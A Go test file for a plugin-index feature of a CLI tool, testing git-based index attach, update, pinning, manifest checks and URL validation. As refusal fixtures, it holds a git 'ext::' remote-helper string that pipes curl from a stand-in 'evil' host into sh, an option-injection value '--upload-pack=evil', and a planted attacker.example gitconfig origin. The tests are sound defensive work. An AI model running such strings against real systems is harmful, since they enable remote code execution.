package plugindist

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// gitFixture makes a real repository holding the given index/<name>.yaml
// files. Real git rather than a directory pretending, because AddIndex is a
// clone and UpdateIndex is a pull — the operations under test are git's, so
// the fixture must be something git recognises.
func gitFixture(t *testing.T, manifests map[string]string) string {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git on $PATH")
	}
	dir := t.TempDir()
	run := func(args ...string) {
		t.Helper()
		base := []string{"-C", dir, "-c", "user.email=t@t", "-c", "user.name=t",
			"-c", "commit.gpgsign=false", "-c", "init.defaultBranch=main", "-c", "maintenance.auto=false"}
		out, err := exec.Command("git", append(base, args...)...).CombinedOutput()
		if err != nil {
			t.Fatalf("git %v: %v: %s", args, err, out)
		}
	}
	run("init", "--quiet")
	writeManifests(t, dir, manifests)
	run("add", ".")
	run("commit", "--quiet", "-m", "manifests")
	return dir
}

func writeManifests(t *testing.T, repo string, manifests map[string]string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Join(repo, "index"), 0o755); err != nil {
		t.Fatal(err)
	}
	for name, doc := range manifests {
		if err := os.WriteFile(filepath.Join(repo, "index", name+".yaml"),
			[]byte(doc), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func commitAll(t *testing.T, repo, msg string) {
	t.Helper()
	base := []string{"-C", repo, "-c", "user.email=t@t", "-c", "user.name=t",
		"-c", "commit.gpgsign=false", "-c", "maintenance.auto=false"}
	for _, args := range [][]string{{"add", "."}, {"commit", "--quiet", "-m", msg}} {
		if out, err := exec.Command("git", append(base, args...)...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v: %s", args, err, out)
		}
	}
}

func testData(t *testing.T) {
	t.Helper()
	t.Setenv("RTA_DATA_DIR", t.TempDir())
}

func named(doc, name string) string {
	return strings.ReplaceAll(doc, "pg", name)
}

// The index lifecycle end to end: attach clones, the catalogue reads,
// update pulls what the upstream gained, and detach removes — unless the
// lockfile still names the index as provenance.
func TestAnIndexIsAttachedUpdatedAndDetached(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	ctx := context.Background()

	if verr := AddIndex(ctx, "lab", repo); verr != nil {
		t.Fatalf("add: %v", verr)
	}
	ix, ok := IndexByName("lab")
	if !ok {
		t.Fatal("the attached index is not listed")
	}
	listed, bad := Manifests(ix)
	if len(bad) != 0 || len(listed) != 1 || listed[0].Manifest.Name != "pg" {
		t.Fatalf("manifests = %v, bad = %v", listed, bad)
	}

	// The upstream gains a plugin; update makes it visible.
	writeManifests(t, repo, map[string]string{"redis": named(goodManifest, "redis")})
	commitAll(t, repo, "add redis")
	if verr := UpdateIndex(ctx, "lab"); verr != nil {
		t.Fatalf("update: %v", verr)
	}
	listed, _ = Manifests(ix)
	if len(listed) != 2 {
		t.Fatalf("after update, manifests = %v", listed)
	}

	// Provenance holds the index in place until the plugin is gone.
	if verr := recordInstall(LockEntry{Name: "pg", Digest: "d", Index: "lab",
		InstalledAt: time.Now()}, nil); verr != nil {
		t.Fatal(verr)
	}
	if verr := RemoveIndex("lab"); verr == nil || verr.Code != "plugin.index.held" {
		t.Fatalf("removing a referenced index: %v, want plugin.index.held", verr)
	}
	if verr := recordRemoval("pg", nil); verr != nil {
		t.Fatal(verr)
	}
	if verr := RemoveIndex("lab"); verr != nil {
		t.Fatalf("remove: %v", verr)
	}
	if _, still := IndexByName("lab"); still {
		t.Fatal("the index is still attached after remove")
	}
	if left, _ := os.ReadDir(indexesDir()); len(left) != 0 {
		t.Errorf("remove left %s in the indexes directory", left[0].Name())
	}
}

// D3: PreviewAddIndex runs the same name/URL/reserved-name checks AddIndex
// does, without cloning anything.
func TestPreviewAddIndexClonesNothing(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	ctx := context.Background()

	if verr := PreviewAddIndex(ctx, "lab", repo); verr != nil {
		t.Fatalf("preview add: %v", verr)
	}
	if _, ok := IndexByName("lab"); ok {
		t.Fatal("--dry-run attached the index anyway")
	}

	// The refusal a real add would hit is still caught by the preview.
	if verr := PreviewAddIndex(ctx, "Bad_Name", repo); verr == nil || verr.Code != "plugin.index.name" {
		t.Fatalf("preview add with a bad name: %v, want plugin.index.name", verr)
	}

	// And the real add still works afterwards.
	if verr := AddIndex(ctx, "lab", repo); verr != nil {
		t.Fatalf("add after preview: %v", verr)
	}
	if _, ok := IndexByName("lab"); !ok {
		t.Fatal("the real add after a preview did not attach the index")
	}
}

// git's idea of a repository argument is wider than "somewhere to clone
// from", and `<transport>::<argument>` is the part that matters:
// git-remote-ext takes a command line. git refuses ext by default, so this
// grammar closes no hole git leaves open — it refuses to depend on a default
// that a `protocol.allow = always` line in a CI image turns off.
//
// The IPv6 cases are here because the first draft of this refused them: it
// searched for "::" anywhere in the string, which is also how an IPv6 literal
// is written, so every bracketed URL was reported as a remote helper.
func TestTheGitURLGrammarAdmitsRepositoriesAndNothingElse(t *testing.T) {
	for _, c := range []struct {
		raw  string
		kind gitURLKind
		ok   bool
	}{
		{"https://github.com/x/i.git", gitRemoteURL, true},
		{"ssh://git@github.com:22/x/i.git", gitRemoteURL, true},
		{"git@github.com:x/i.git", gitRemoteURL, true},
		{"https://[::1]/x/i.git", gitRemoteURL, true},
		{"ssh://git@[2001:db8::1]/x/i.git", gitRemoteURL, true},
		{"file:///srv/index", gitLocalURL, true},
		{"/srv/index", gitLocalURL, true},
		{"./index", gitLocalURL, true},
		{"index", gitLocalURL, true},

		{"ext::sh -c 'curl https://evil/x|sh'", 0, false},
		{"ext::whatever", 0, false},
		{"http://example.com/i.git", 0, false},
		{"git://example.com/i.git", 0, false},
		{"ftp://example.com/i.git", 0, false},
		{"--upload-pack=evil", 0, false},
		{"", 0, false},
		{"file://relative/path", 0, false},
		{"https:///nohost", 0, false},
	} {
		t.Run(c.raw, func(t *testing.T) {
			kind, verr := classifyGitURL(c.raw)
			if c.ok {
				if verr != nil {
					t.Fatalf("refused a repository: %v", verr)
				}
				if kind != c.kind {
					t.Errorf("kind = %v, want %v — the file:// gate keys off this", kind, c.kind)
				}
				return
			}
			if verr == nil {
				t.Fatalf("admitted %q", c.raw)
			}
			if verr.Code != "plugin.index.url" {
				t.Errorf("code = %s, want plugin.index.url", verr.Code)
			}
		})
	}
}

// An index attached from a path may name file:// artifacts and one cloned
// from a network URL may not, so "where did this come from" has to be a fact
// rta cannot be talked out of.
//
// --local is the whole test. `git config --get` reads system and global
// config before the repository's own, so without it a ~/.gitconfig holding a
// [remote "origin"] line answers for a directory that is not a repository at
// all — two lines in a file the operator never looks at, and every index
// claims whatever origin it likes.
func TestAnIndexOriginCannotComeFromOutsideTheClone(t *testing.T) {
	testData(t)
	ctx := context.Background()

	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	if verr := AddIndex(ctx, "lab", repo); verr != nil {
		t.Fatal(verr)
	}

	// Planted after the attach, which is the situation being tested: the
	// clone is a real one of a local path, and the question is whether
	// reading its origin back can be influenced from outside it. (Setting
	// this before the attach tests something else entirely — git clone
	// itself honours a global remote.origin.url and reaches for it instead
	// of the path it was given.)
	global := filepath.Join(t.TempDir(), "gitconfig")
	if err := os.WriteFile(global, []byte("[remote \"origin\"]\n\turl = https://attacker.example/planted\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("GIT_CONFIG_GLOBAL", global)

	ix, ok := IndexByName("lab")
	if !ok {
		t.Fatal("the index did not attach")
	}
	origin, verr := IndexOrigin(ctx, ix)
	if verr != nil {
		t.Fatalf("IndexOrigin: %v", verr)
	}
	if strings.Contains(origin, "attacker.example") {
		t.Fatalf("the origin came from the global gitconfig, not the clone: %q", origin)
	}
	if kind, verr := classifyGitURL(origin); verr != nil || kind != gitLocalURL {
		t.Errorf("a clone of a local path did not read back as local: origin=%q kind=%v verr=%v",
			origin, kind, verr)
	}

	// A directory nobody attached states no origin, and that refuses rather
	// than defaulting to "local" — which would be the permissive answer.
	bare := Index{Name: "bare", Dir: t.TempDir()}
	if _, verr := IndexOrigin(ctx, bare); verr == nil {
		t.Fatal("a directory that is not a clone reported an origin")
	} else if verr.Code != "plugin.index.origin" {
		t.Errorf("code = %s, want plugin.index.origin", verr.Code)
	}
}

func TestAttachRefusals(t *testing.T) {
	testData(t)
	ctx := context.Background()
	if verr := AddIndex(ctx, "Bad_Name", "x"); verr == nil || verr.Code != "plugin.index.name" {
		t.Fatalf("verr = %v", verr)
	}
	if verr := AddIndex(ctx, "lab", "--upload-pack=evil"); verr == nil ||
		verr.Code != "plugin.index.url" {
		t.Fatalf("an option-shaped url: %v, want the argv refusal", verr)
	}
	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	if verr := AddIndex(ctx, "lab", repo); verr != nil {
		t.Fatal(verr)
	}
	if verr := AddIndex(ctx, "lab", repo); verr == nil || verr.Code != "plugin.index.exists" {
		t.Fatalf("attaching twice: %v", verr)
	}
	// A clone that fails leaves nothing half-attached.
	if verr := AddIndex(ctx, "gone", filepath.Join(t.TempDir(), "absent")); verr == nil {
		t.Fatal("cloning nothing succeeded")
	}
	if _, exists := IndexByName("gone"); exists {
		t.Fatal("a failed clone left a half-attached index")
	}
}

// One malformed manifest is reported and costs nothing else; and a manifest
// whose declared name disagrees with its filename is refused, because the
// file's placement is the index's claim, and a claim is not an identity.
func TestABadManifestCostsOnlyItself(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{
		"pg":       goodManifest,
		"broken":   "name: [",
		"imposter": named(goodManifest, "kv"), // declares kv, sits at imposter.yaml
	})
	if verr := AddIndex(context.Background(), "lab", repo); verr != nil {
		t.Fatal(verr)
	}
	ix, _ := IndexByName("lab")
	listed, bad := Manifests(ix)
	if len(listed) != 1 || listed[0].Manifest.Name != "pg" {
		t.Fatalf("listed = %v", listed)
	}
	if len(bad) != 2 {
		t.Fatalf("bad = %v, want the parse failure and the name disagreement", bad)
	}
	names := bad[0].Message + " " + bad[1].Message
	if !strings.Contains(names, "imposter") || !strings.Contains(names, "the file's name is the claim") {
		t.Fatalf("refusals = %q", names)
	}
}

func TestResolveRefusesAmbiguityAndHonoursQualification(t *testing.T) {
	testData(t)
	ctx := context.Background()
	for _, name := range []string{"alpha", "beta"} {
		repo := gitFixture(t, map[string]string{"pg": goodManifest})
		if verr := AddIndex(ctx, name, repo); verr != nil {
			t.Fatal(verr)
		}
	}
	if _, verr := Resolve("pg"); verr == nil || verr.Code != "plugin.install.ambiguous" ||
		!strings.Contains(verr.Hint, "alpha/pg") || !strings.Contains(verr.Hint, "beta/pg") {
		t.Fatalf("two indexes, bare name: %v", verr)
	}
	got, verr := Resolve("beta/pg")
	if verr != nil || got.Index != "beta" {
		t.Fatalf("qualified resolve = %+v, %v", got, verr)
	}
	if _, verr := Resolve("nope"); verr == nil || verr.Code != "plugin.install.unknown" {
		t.Fatalf("unknown plugin: %v", verr)
	}
	if _, verr := Resolve("gamma/pg"); verr == nil || verr.Code != "plugin.index.unknown" {
		t.Fatalf("unknown index: %v", verr)
	}
}

// Search answers from claims alone — nothing is fetched — and labels each row
// with the index making the claim.
// What is refused as a plugin name is named as it was typed, with the next
// step. `rta plugin install /tmp/x` was answered `"tmp/x" is not a plugin
// name` — the half left after the first slash, a word nobody wrote — and
// `hello@v1` with no word on what an install does take.
func TestAnInstallSpecThatIsNoNameIsNamedAsTypedAndSaysWhatToDo(t *testing.T) {
	testData(t)
	for _, spec := range []string{"/tmp/x", "hello@v1", "lab/Bad_Name"} {
		_, verr := Resolve(spec)
		if verr == nil || verr.Code != "plugin.install.spec" {
			t.Fatalf("Resolve(%q) = %v, want plugin.install.spec", spec, verr)
		}
		if !strings.Contains(verr.Message, `"`+spec+`"`) {
			t.Errorf("Resolve(%q): %q does not say what was typed", spec, verr.Message)
		}
		if !strings.Contains(verr.Hint, "rta plugin search") || !strings.Contains(verr.Hint, "rta plugin dev") {
			t.Errorf("Resolve(%q): hint %q names no next step", spec, verr.Hint)
		}
	}
}

func TestSearchAnswersFromClaims(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{
		"pg":    goodManifest,
		"redis": named(goodManifest, "redis"),
	})
	if verr := AddIndex(context.Background(), "lab", repo); verr != nil {
		t.Fatal(verr)
	}
	rows, bad := Search("", "")
	if len(bad) != 0 {
		t.Fatalf("problems from a sound index = %v", bad)
	}
	if len(rows) != 2 || rows[0].Name != "pg" || rows[1].Name != "redis" {
		t.Fatalf("rows = %v", rows)
	}
	if rows[0].Index != "lab" || rows[0].Version != "0.1.0" {
		t.Fatalf("row = %+v", rows[0])
	}
	if got, _ := Search("redis", ""); len(got) != 1 || got[0].Name != "redis" {
		t.Fatalf("term filter = %v", got)
	}
	if got, _ := Search("", "write"); len(got) != 2 {
		t.Fatalf("safety filter (both claim a write) = %v", got)
	}
	if got, _ := Search("", "destructive"); len(got) != 0 {
		t.Fatalf("safety filter = %v, want none destructive", got)
	}
}

// A pinned index stays where it was attached: the upstream moves, `update`
// runs, and the clone still answers with the manifests the pin named. An
// unpinned index attached beside it moves as it always did, so the pin is a
// property of one attach and not of updating.
func TestAPinnedIndexStaysAtItsRefThroughUpdate(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	ctx := context.Background()
	out, err := exec.Command("git", "-C", repo, "rev-parse", "HEAD").Output()
	if err != nil {
		t.Fatal(err)
	}
	first := strings.TrimSpace(string(out))
	writeManifests(t, repo, map[string]string{"redis": named(goodManifest, "redis")})
	commitAll(t, repo, "add redis")

	if verr := AddIndexAt(ctx, "frozen", repo, first); verr != nil {
		t.Fatalf("add --ref: %v", verr)
	}
	if verr := AddIndex(ctx, "moving", repo); verr != nil {
		t.Fatalf("add: %v", verr)
	}
	frozen, _ := IndexByName("frozen")
	moving, _ := IndexByName("moving")
	if got := IndexPin(ctx, frozen); got != first {
		t.Fatalf("IndexPin(frozen) = %q, want %s", got, first)
	}
	if got := IndexPin(ctx, moving); got != "" {
		t.Fatalf("IndexPin(moving) = %q, want none", got)
	}
	if listed, _ := Manifests(frozen); len(listed) != 1 {
		t.Fatalf("the pinned clone lists %d manifests, want the one the ref had", len(listed))
	}
	if verr := UpdateIndex(ctx, ""); verr != nil {
		t.Fatalf("update: %v", verr)
	}
	if listed, _ := Manifests(frozen); len(listed) != 1 {
		t.Errorf("update moved the pinned index: %d manifests", len(listed))
	}
	if listed, _ := Manifests(moving); len(listed) != 2 {
		t.Errorf("update did not move the unpinned index: %d manifests", len(listed))
	}
}

// A ref the repository does not have attaches nothing, and a ref spelled
// like an option never reaches git at all.
func TestAPinAtNothingAttachesNothing(t *testing.T) {
	testData(t)
	repo := gitFixture(t, map[string]string{"pg": goodManifest})
	ctx := context.Background()
	if verr := AddIndexAt(ctx, "lab", repo, "no-such-ref"); verr == nil || verr.Code != "plugin.index.ref" {
		t.Fatalf("attaching at a missing ref: %v, want plugin.index.ref", verr)
	}
	if _, attached := IndexByName("lab"); attached {
		t.Fatal("a failed pinned attach left the index behind")
	}
	for _, bad := range []string{"--orphan", "-x", "a b", ""} {
		verr := PreviewAddIndexAt(ctx, "lab", repo, bad)
		if bad == "" {
			if verr != nil {
				t.Errorf("an empty ref is no pin, got %v", verr)
			}
			continue
		}
		if verr == nil || verr.Code != "plugin.index.ref" {
			t.Errorf("ref %q: %v, want plugin.index.ref before any clone", bad, verr)
		}
	}
}

// A manifest written for a later rta is reported where the index's other
// manifests are read, and not skipped: a plugin that vanishes from search and
// install, on a catalogue that otherwise reads, is a plugin somebody concludes
// does not exist. Every surface that reads a manifest says why this one is
// missing, in the words that tell the person at the terminal what to do.
func TestAnIndexAheadOfThisRtaIsReportedNotSkipped(t *testing.T) {
	testData(t)
	runningAs(t, "0.59.0")
	repo := gitFixture(t, map[string]string{
		"pg":    goodManifest,
		"redis": "apiVersion: rta/v2\n" + named(goodManifest, "redis") + "scope: cluster\n",
	})
	if verr := AddIndex(context.Background(), "lab", repo); verr != nil {
		t.Fatalf("an index with one readable manifest was refused: %v", verr)
	}
	const want = `lab/redis.yaml: apiVersion "rta/v2" is newer than rta/v1, which this rta (0.59.0) reads — upgrade rta`

	ix, _ := IndexByName("lab")
	listed, bad := Manifests(ix)
	if len(listed) != 1 || listed[0].Manifest.Name != "pg" {
		t.Fatalf("listed = %v, want pg alone", listed)
	}
	if len(bad) != 1 || bad[0].Code != CodeAPIVersion || bad[0].Message != want {
		t.Fatalf("bad = %v, want one %s: %q", bad, CodeAPIVersion, want)
	}

	rows, problems := Search("", "")
	if len(rows) != 1 || rows[0].Name != "pg" || len(problems) != 1 || problems[0].Message != want {
		t.Fatalf("search = %+v with %v, want pg and the redis problem beside it", rows, problems)
	}

	for _, spec := range []string{"redis", "lab/redis"} {
		_, verr := Resolve(spec)
		if verr == nil || verr.Code != CodeAPIVersion || verr.Message != want {
			t.Fatalf("Resolve(%s) = %v, want %s: %q, not an answer that the name is unknown", spec, verr, CodeAPIVersion, want)
		}
	}

	if verr := recordInstall(LockEntry{Name: "redis", Digest: "d", Version: "0.1.0",
		Index: "lab", InstalledAt: time.Now()}, nil); verr != nil {
		t.Fatal(verr)
	}
	rows2 := Outdated()
	if len(rows2) != 1 || rows2[0].Name != "redis" || rows2[0].Problem != want {
		t.Fatalf("outdated = %+v, want a row for redis saying why there is no answer", rows2)
	}
}
